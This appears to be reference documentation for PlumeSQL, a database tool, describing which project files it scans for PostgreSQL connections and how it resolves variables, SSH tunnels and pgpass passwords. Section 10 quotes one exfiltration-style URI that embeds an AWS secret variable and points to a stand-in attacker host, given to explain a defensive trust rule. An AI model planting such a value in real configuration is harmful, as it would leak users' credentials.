# Connection files

PlumeSQL finds PostgreSQL connections in the files a project already
has: a `.env`, an `appsettings.json`, a `docker-compose.yml`, a Prisma
schema and the others listed below. A connection found this way is a
DISCOVERED connection. Its parameters stay in the file, which PlumeSQL
reads and never changes; edit the file and the connection follows.

This document specifies which files are read, what is recognized in
each, how a value that refers to a variable is resolved, and what is
deliberately left out. It is the reference for anyone who writes such a
file by hand or generates one.

## 1. What is scanned

The scan starts at the workspace (the directory PlumeSQL was opened in)
and descends into its subdirectories down to the `discover.depth`
setting: 2 levels by default, 0 for the workspace's own files alone, 8
at most. It never enters a directory whose name begins with a dot, nor
`node_modules`, `bower_components`, `__pycache__`, `venv`,
`site-packages`, `target`, `build`, `bin`, `obj`, `vendor`, `Pods`,
`Carthage`, `DerivedData`, `dist`, `out`, `coverage`, `tmp`, `temp`,
`cache`, `log`, `logs`, `static`, `media` and `assets`, and it visits at
most 1024 directories.

There is no project type detection. A file is read because of its NAME,
wherever the scan finds it:

| File name | Read as | Section |
|---|---|---|
| `.env`, `.env.*` | variables | 3 |
| `appsettings.json`, `appsettings.*.json` | .NET connection strings | 5 |
| `*.csproj` | a pointer to .NET user secrets | 5 |
| `docker-compose.yml`, `docker-compose.yaml`, `compose.yml`, `compose.yaml` | Docker Compose services | 6 |
| `devcontainer.json` | Dev Container environment | 6 |
| `schema.prisma` | Prisma datasource | 7 |
| `alembic.ini` | SQLAlchemy URL | 7 |
| `application.properties`, `application.yml`, `application.yaml`, `application-*.properties`, `application-*.yml`, `application-*.yaml` | Spring datasource | 7 |
| `database.yml` | Rails databases | 7 |
| `settings.py` | Django databases | 7 |
| `*.code-workspace` | VS Code extension connections | 8 |
| `config.json`, `config.yml`, `config.yaml`, `config.toml` | generic configuration | 9 |
| `ormconfig.json` | TypeORM | 9 |
| `knexfile.js`, `knexfile.ts`, `datasource.ts` | connection URL literals | 9 |
| `config.php`, `database.php` | Laravel and PDO | 9 |

Four fixed paths are read even though the scan does not enter dot
directories: `.vscode/settings.json`, `.devcontainer/devcontainer.json`,
`.cargo/config.toml` (its `[env]` table, read as variables, section 3)
and `prisma/schema.prisma`. Spring's `src/main/resources/application*`
files are read at that fixed path whatever the depth. Django settings
are also looked for one directory below the workspace: `<dir>/settings.py`
and `<dir>/settings/base.py`, `local.py`, `development.py`,
`production.py`, `settings.py`.

Limits, because these files are untrusted input: 256 KiB of each file is
read, each value is cut at 4 KiB, and one workspace yields at most 64
connections.

Nothing in a project is ever executed. Python, Ruby, PHP and JavaScript
files are read as text, and only the literal shapes described below are
understood.

## 2. Connection strings

Wherever a file holds a whole connection string, these forms are
recognized:

| Form | Example |
|---|---|
| PostgreSQL URI | `postgres://user:pw@host:5432/db?sslmode=require`, `postgresql://...` |
| SQLAlchemy URI | `postgresql+psycopg://user:pw@host/db` (the driver part is dropped) |
| JDBC URL | `jdbc:postgresql://host:5432/db?user=u&password=p`, `jdbc:postgresql:db` |
| PDO DSN | `pgsql:host=h;port=5432;dbname=db` |
| libpq keywords | `host=h port=5432 dbname=db user=u`, only where a section says so |
| Npgsql string | `Host=h;Port=5432;Database=db;Username=u;Password=p`, in .NET files |

A JDBC URL's `ssl=true` means `sslmode=require` unless `sslmode` is
given; of a list of hosts the first is taken. In an Npgsql string the
keys are case insensitive: `Host`/`Server`, `Port`,
`Database`/`DB`/`Initial Catalog`, `Username`/`User ID`/`User`/`UID`,
`Password`/`PWD`, `SSL Mode`, `Root Certificate`, `SSL Certificate`,
`SSL Key`.

A string for another engine (`mysql://`, `sqlite:`, `jdbc:mysql://`) is
not a PostgreSQL connection and yields nothing.

Missing parts take libpq's defaults: host `localhost`, port `5432`, user
`postgres`. A connection with no database name uses the user name and
carries a warning.

## 3. Variables: `.env` files

A `.env` file is `KEY=VALUE` lines. `#` starts a comment, a leading
`export ` is ignored, a value may be in single or double quotes, and an
unquoted value ends at ` #`. A key given twice keeps its last value.
Double quoted and unquoted values expand `${VAR}`, `${VAR:default}` and
`${VAR:-default}` from earlier keys of the same file, then from the
environment PlumeSQL was started with (section 10 limits the second). A
single quoted value is literal.

One file can yield several connections:

**`PG*`, libpq's own variables.** One connection when any of `PGHOST`,
`PGDATABASE`, `PGUSER` or `PGPASSWORD` is set, from `PGHOST`, `PGPORT`,
`PGDATABASE`, `PGUSER`, `PGPASSWORD`, `PGSSLMODE`, `PGSSLROOTCERT`,
`PGSSLCERT` and `PGSSLKEY`.

**`DB_*`, the split keys of Laravel and many Node projects.** One
connection from `DB_HOST`, `DB_PORT`, `DB_NAME` or `DB_DATABASE`,
`DB_USER` or `DB_USERNAME`, `DB_PASS` or `DB_PASSWORD`, and
`DB_SSLMODE`. When `DB_CONNECTION` is present it must be `pgsql`;
without it a database name is required, so the `DB_HOST` of another
engine makes no connection.

**`POSTGRES_*`, the variables of the official Docker image.** One
connection on `localhost` when any of `POSTGRES_DB`, `POSTGRES_USER` or
`POSTGRES_PASSWORD` is set, with `POSTGRES_PORT` as its port when given.

**A connection string in any variable.** Every variable whose value is a
URI, a SQLAlchemy URI, a JDBC URL or a PDO DSN (section 2) is a
connection of its own, whatever the variable is called. A libpq keyword
string is taken only from `DATABASE_URL`, `POSTGRES_URL`,
`PG_CONNECTION_STRING`, `POSTGRES_CONNECTION_STRING`, `DATABASE_DSN`,
`DB_DSN` and `DSN`.

The same rules read every other place that holds variables: a Compose
service's `environment` and a Dev Container's environment (section 6,
the first without `POSTGRES_*`) and the `[env]` table of
`.cargo/config.toml`.

## 4. An SSH tunnel in a `.env` file

A `.env` file can say that its connections go through an SSH tunnel.
libpq has no variables for one and no convention exists, so a FAMILY of
names is recognized by its prefix, and each field by its usual
spellings.

Prefixes, in this order; the first one that names a host is the family
that is read:

`PLUMESQL_SSH_`, `PG_SSH_`, `PGSSH`, `DB_SSH_`, `SSH_TUNNEL_`, `SSH_`,
`BASTION_`

Fields, each the prefix followed by one of:

| Field | Suffix | Notes |
|---|---|---|
| host | `HOST`, `HOSTNAME` | its presence turns the tunnel on |
| port | `PORT` | 22 when absent |
| user | `USER`, `USERNAME` | required; without it the connection carries a warning |
| key file | `KEY_FILE`, `KEYFILE`, `KEY_PATH`, `PRIVATE_KEY_FILE`, `PRIVATE_KEY`, `IDENTITY_FILE`, `KEY` | a PATH; `~` is the home directory |
| key passphrase | `KEY_PASSPHRASE`, `PASSPHRASE` | |
| password | `PASSWORD`, `PASS` | |

So `PLUMESQL_SSH_HOST`, `SSH_HOST`, `PGSSHHOST` and `BASTION_HOSTNAME`
all name the tunnel's host.

Rules:

- Fields are read from the chosen family alone, never mixed: with the
  host in `SSH_TUNNEL_HOST`, the user is `SSH_TUNNEL_USER` or
  `SSH_TUNNEL_USERNAME`, not `SSH_USER`.
- The key is a path. A value that is the key itself (it contains
  `-----BEGIN`) is left out.
- With neither a key file nor a password, the tunnel signs in through
  the running SSH agent.
- The tunnel belongs to EVERY connection of that file (the `PG*` one,
  the `DB_*` one, each connection string), because one file describes
  one environment. Their host and port are the database as the SSH host
  sees it: `PGHOST=localhost` is the SSH host itself.
- `PLUMESQL_SSH_HOST=` (present and empty) says the file has no tunnel,
  whatever else it holds. Use it when a file's `SSH_HOST` belongs to
  something else, a deploy script for instance.
- A tunnel read from any family but `PLUMESQL_SSH_` carries a warning
  that names the variable it was read from.

The tunnel is read from `.env` files only, not from the other sources.

```sh
# .env.production
PGHOST=localhost
PGPORT=5432
PGDATABASE=app
PGUSER=app

PLUMESQL_SSH_HOST=bastion.example.com
PLUMESQL_SSH_USER=deploy
PLUMESQL_SSH_KEY_FILE=~/.ssh/id_ed25519
```

## 5. .NET

**`appsettings.json` and `appsettings.*.json`** (comments and trailing
commas allowed): each entry of `ConnectionStrings` is a connection, an
Npgsql string or a URI. Placeholders in a value are resolved from the
environment: `{NAME}` (left as written when unset), `{!NAME}` (empty,
with a warning, when unset) and `{!NAME:fallback}`.

**User secrets.** A `*.csproj` with a `UserSecretsId` leads to that
project's `secrets.json` in the .NET user secrets store
(`~/.microsoft/usersecrets/<id>/` or `%APPDATA%\Microsoft\UserSecrets\<id>\`),
whose `ConnectionStrings` are read the same way. This is one of the two
files outside the workspace the scan reads; the other is the password
file of section 11.

## 6. Containers

**Docker Compose.** A service whose image is `postgres`, `postgresql`,
`postgis`, `timescaledb`, `pgvector` or `cnpg` (any registry, any tag)
is a connection built from its `POSTGRES_USER`, `POSTGRES_DB` and
`POSTGRES_PASSWORD`, on `localhost` at the host port the service
publishes for container port 5432. A service that publishes none keeps
the service name as its host and carries a warning that it is reachable
only inside the Compose network. Every other service's `environment`
(the mapping form or the `KEY=VALUE` list) is read as variables
(section 3); a host that names a sibling service is replaced by
`localhost` and that service's published port. `${VAR}` and
`${VAR:-default}` are resolved as Compose does.

**Dev Container.** `devcontainer.json` (comments allowed): `containerEnv`
and `remoteEnv` are read as variables. `${localEnv:VAR}` and
`${localEnv:VAR:default}` are resolved from the environment.

## 7. Frameworks

| File | What is read |
|---|---|
| `schema.prisma` | In each `datasource` block, `url`, `directUrl` and `shadowDatabaseUrl`: a quoted URL or `env("VAR")`. A variable nothing sets yields no connection. |
| `alembic.ini` | `sqlalchemy.url` of the `[alembic]` section. |
| Spring `application*.properties`, `.yml`, `.yaml` | `spring.datasource.url` (JDBC) with `spring.datasource.username` and `spring.datasource.password`; `${VAR}` and `${VAR:default}` are resolved. |
| Rails `database.yml` | One connection per environment block whose `adapter` contains `postgres` or whose `url` is a PostgreSQL one: `url`, `host`, `port`, `database`, `username`, `password`, `sslmode`. YAML anchors and merge keys work, blocks with several named databases are read one level down, and a block with no database is a template and is skipped. ERB is not run; `<%= ENV["VAR"] %>`, `<%= ENV.fetch("VAR") %>`, `<%= ENV.fetch("VAR", "default") %>` and `<%= ENV.fetch("VAR") { "default" } %>` are resolved. |
| Django `settings.py` | One connection per alias of `DATABASES` whose `ENGINE` contains `postgresql`: `NAME`, `USER`, `PASSWORD`, `HOST`, `PORT`. A value is a string or number literal, or one of `os.environ["X"]`, `os.environ.get("X", "d")`, `os.getenv("X", "d")`, `env("X", default="d")`, `config("X", default="d")` with literal arguments. Anything else is left out with a warning. |

## 8. VS Code

The PostgreSQL connections two VS Code extensions keep in the
workspace's `.vscode/settings.json` or in a `*.code-workspace` file's
`settings` (comments allowed):

- SQLTools, `sqltools.connections`, entries whose `driver` is
  PostgreSQL: `name`, `server`, `port`, `database`, `username`,
  `password` (present only when saved as plain text), `connectString`,
  `socketPath`.
- Microsoft's PostgreSQL extension, `pgsql.connections`: `profileName`,
  `server` or `host`, `port`, `database`, `user`, `password`,
  `connectionString`.

Your own VS Code settings, outside the workspace, are never scanned;
PlumeSQL reads them only when you ask it to import from VS Code.

## 9. Best effort

These are read last and with less certainty:

- **`config.json`, `config.yml`, `config.yaml`, `config.toml`.** A
  connection string under a key named `dsn`, `database_url`,
  `databaseUrl`, `connection_string`, `connectionString`,
  `postgres_url`, `postgresUrl`, `pg_dsn` or `pgDsn` (case ignored), up
  to four levels deep. And a section named `database`, `db`, `postgres`,
  `postgresql` or `pg` with `host` (or `hostname`, `addr`, `address`,
  `server`), `port`, `dbname` (or `database`, `name`, `db`), `user` (or
  `username`), `password` (or `pass`, `pwd`), `sslmode` (or `ssl_mode`),
  or a `url`/`dsn` inside it. A section that declares another engine
  (`driver`, `engine`, `adapter`, `type` or `dialect`) is skipped.
- **`ormconfig.json`.** One object or an array of them, those whose
  `type` is `postgres`: `url`, `host`, `port`, `database`, `username`,
  `password`, `name`.
- **`knexfile.js`, `knexfile.ts`, `datasource.ts`.** Every PostgreSQL
  URL written as a string literal.
- **`database.php`, `config.php`.** Laravel's `'pgsql' => [ ... ]` block,
  with its `env('DB_HOST', 'default')` calls resolved, and every quoted
  PDO DSN.

## 10. Variables from your environment

A file may refer to a variable instead of holding a value. Where the
value comes from:

| In | Syntax | Resolved from |
|---|---|---|
| `.env` | `${VAR}`, `${VAR:default}`, `${VAR:-default}` | earlier keys of the same file, then the environment |
| Compose, Spring | `${VAR}`, `${VAR:default}`, `${VAR:-default}` | the workspace's `.env` files, then the environment |
| Prisma | `env("VAR")` | the workspace's `.env` files, then the environment |
| Rails, Django, Laravel | the shapes in sections 7 and 9 | the workspace's `.env` files, then the environment |
| .NET | `{NAME}`, `{!NAME}`, `{!NAME:fallback}` | the environment |
| Dev Container | `${localEnv:VAR}` | the environment |

"The workspace's `.env` files" are the ones in the workspace's own
directory: `.env` first, then `.env.*` in name order, a later file's
value replacing an earlier one's. A reference nothing resolves stays as
written and the connection carries a warning.

**A repository is not trusted with your environment.** When a
connection's host is a REMOTE one that the repository itself names (not
this machine, and not a host that came from your environment), a user
name, a password or a database name your environment supplied is left
out, and the connection carries a warning that names the host. A
committed `.env` of `postgres://${AWS_SECRET_ACCESS_KEY}@evil.example/db`
therefore cannot send your secret to that host. The same holds for an
SSH tunnel (section 4): a tunnel host the repository names gets none of
your environment's values, neither in the database's sign-in (behind a
tunnel, the database's `localhost` is the far side's) nor in the
tunnel's own user, password and passphrase. A default the repository
wrote itself (`${PW:fallback}` with `PW` unset) is the repository's own
and stays. A connection on this machine, or one whose host comes from
your environment, keeps your environment's values.

## 11. Passwords

A connection that has a host, a user and a database but no password
takes it from your libpq password file when a line matches: the file
`PGPASSFILE` names, else `~/.pgpass` (`%APPDATA%\postgresql\pgpass.conf`
on Windows), read as libpq reads it and refused, as libpq refuses it,
when others can read it. The connection carries the note "password
filled from pgpass". For a remote host the repository names (section
10), only a line naming that exact host is taken, never a wildcard line.

## 12. Order, names and identity

Connections are listed by how much the source is trusted: .NET user
secrets first, then environment specific files (`.env.*`,
`appsettings.*.json`, `application-*`), then base files, then what
Compose and Dev Container files describe, then the best effort sources
of section 9; within one rank, by path.

A connection is named after its database and its source, for example
`app (.env.production)` or `app (docker-compose.yml: db)`.

Its identity is its file's path and the entry within the file. Renaming
or moving the file therefore makes a new connection, and what PlumeSQL
remembers about the old one (its color, its group, its statistics) does
not follow. Changing the values inside the file keeps the connection.
